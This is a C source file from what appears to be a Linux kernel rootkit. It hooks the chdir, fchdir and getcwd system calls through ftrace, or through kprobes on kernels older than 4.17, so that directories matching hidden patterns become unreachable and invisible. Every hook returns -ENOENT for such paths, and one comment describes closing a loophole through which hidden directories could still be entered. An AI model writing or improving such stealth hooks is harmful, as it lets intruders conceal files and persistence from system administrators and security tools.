#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"
#include "../include/nch_str.h"
#include "../include/hiding_directory_def.h"
#include <linux/dcache.h>
#include <linux/limits.h>

static asmlinkage long (*orig_chdir)(const struct pt_regs *);
static asmlinkage long (*orig_chdir32)(const struct pt_regs *);
static asmlinkage long (*orig_fchdir)(const struct pt_regs *);
static asmlinkage long (*orig_fchdir32)(const struct pt_regs *);
static asmlinkage long (*orig_getcwd)(const struct pt_regs *);
static asmlinkage long (*orig_getcwd32)(const struct pt_regs *);

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static notrace long nch_getcwd_common(const struct pt_regs *regs,
                                      char __user *ubuf,
                                      asmlinkage long (*orig)(const struct pt_regs *))
{
    long ret;
    char *kbuf;
    long n;

    ret = orig(regs);
    if (ret <= 0 || !ubuf)
        return ret;
    kbuf = __getname();
    if (!kbuf)
        return ret;
    n = strncpy_from_user(kbuf, ubuf, PATH_MAX - 1);
    if (n > 0) {
        kbuf[n] = '\0';
        if (should_hide_path_kern(kbuf)) {
            __putname(kbuf);
            return -ENOENT;
        }
    }
    __putname(kbuf);
    return ret;
}

static notrace asmlinkage long hook_getcwd(const struct pt_regs *regs)
{
    return nch_getcwd_common(regs, (char __user *)regs->di, orig_getcwd);
}

static notrace asmlinkage long hook_getcwd32(const struct pt_regs *regs)
{
    return nch_getcwd_common(regs, (char __user *)regs->bx, orig_getcwd32);
}
#else
struct nch_getcwd_ctx {
    char __user *buf;
    unsigned long size;
};
#define NCH_GETCWD_BUF 512
static DEFINE_PER_CPU(char[NCH_GETCWD_BUF], nch_getcwd_pcpu_buf);

static int nch_getcwd_entry(struct kretprobe_instance *ri,
                            struct pt_regs *regs)
{
    struct nch_getcwd_ctx *d = (struct nch_getcwd_ctx *)ri->data;
    d->buf = (char __user *)regs->di;
    d->size = (unsigned long)regs->si;
    return 0;
}

static int nch_getcwd_ret(struct kretprobe_instance *ri,
                          struct pt_regs *regs)
{
    struct nch_getcwd_ctx *d = (struct nch_getcwd_ctx *)ri->data;
    long ret = (long)regs->ax;
    char *buf;
    long copied;

    if (ret <= 0 || !d->buf || d->size == 0)
        return 0;
    buf = this_cpu_ptr(nch_getcwd_pcpu_buf);
    pagefault_disable();
    copied = strncpy_from_user(buf, d->buf,
                               min_t(long, min_t(long, ret, (long)d->size),
                                     NCH_GETCWD_BUF - 1));
    pagefault_enable();
    if (copied <= 0)
        return 0;
    buf[copied] = '\0';
    if (should_hide_path_kern_atomic(buf))
        regs->ax = (unsigned long)(-ENOENT);
    return 0;
}
#endif

static notrace asmlinkage long hook_chdir(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_chdir(regs);
}

static notrace asmlinkage long hook_chdir32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_chdir32(regs);
}

/* v6.15 (critic finding): fchdir was not hooked, so a shell already
 * holding an fd to a hidden directory could still enter it. We cannot
 * re-check the path from an fd cheaply without path resolution, but we
 * CAN deny when the dentry name matches a hidden pattern — the same
 * cheap name test the getdents/stat layers use. */
static notrace asmlinkage long hook_fchdir(const struct pt_regs *regs) {
    int fd = (int)regs->di;
    struct fd f;
    struct file *fp;

    f = fdget(fd);
    fp = NCH_FD_FILE(f);
    if (!fp) {
        fdput(f);
        return orig_fchdir(regs);
    }
    if (fp->f_path.dentry && fp->f_path.dentry->d_name.name &&
        nch_should_hide_name(fp->f_path.dentry->d_name.name)) {
        fdput(f);
        return -ENOENT;
    }
    fdput(f);
    return orig_fchdir(regs);
}

static notrace asmlinkage long hook_fchdir32(const struct pt_regs *regs) {
    int fd = (int)regs->bx;
    struct fd f;
    struct file *fp;

    f = fdget(fd);
    fp = NCH_FD_FILE(f);
    if (!fp) {
        fdput(f);
        return orig_fchdir32(regs);
    }
    if (fp->f_path.dentry && fp->f_path.dentry->d_name.name &&
        nch_should_hide_name(fp->f_path.dentry->d_name.name)) {
        fdput(f);
        return -ENOENT;
    }
    fdput(f);
    return orig_fchdir32(regs);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_chdir", hook_chdir, &orig_chdir),
    HOOK("__ia32_sys_chdir", hook_chdir32, &orig_chdir32),
    HOOK("__x64_sys_fchdir", hook_fchdir, &orig_fchdir),
    HOOK("__ia32_sys_fchdir", hook_fchdir32, &orig_fchdir32),
    HOOK("__x64_sys_getcwd", hook_getcwd, &orig_getcwd),
    HOOK("__ia32_sys_getcwd", hook_getcwd32, &orig_getcwd32),
};
#else
/* <4.17: kprobe backend. The plain sys_* wrappers carry the C ABI on
 * both entry modes, so the path is rdi (same as x64). */
static notrace int kpf_chdir(struct pt_regs *regs)
{
    return nch_k_path_blocked((const char __user *)regs->di) ? -ENOENT : 0;
}
static notrace int kpf_fchdir(struct pt_regs *regs)
{
    struct fd f = fdget((int)regs->di);
    struct file *fp = NCH_FD_FILE(f);
    int ret = 0;
    if (fp && fp->f_path.dentry && fp->f_path.dentry->d_name.name &&
        nch_should_hide_name(fp->f_path.dentry->d_name.name))
        ret = -ENOENT;
    fdput(f);
    return ret;
}
static int (*kp_chdir)(struct pt_regs *);
static int (*kp_fchdir)(struct pt_regs *);
static struct ftrace_hook hooks[] = {
    HOOK("sys_chdir",  kpf_chdir,  &kp_chdir),
    HOOK("sys_fchdir", kpf_fchdir, &kp_fchdir),
    KHOOK_KRET("sys_getcwd", nch_getcwd_entry, nch_getcwd_ret,
               sizeof(struct nch_getcwd_ctx)),
};
#endif

notrace int hiding_chdir_init(void) {
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_chdir_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
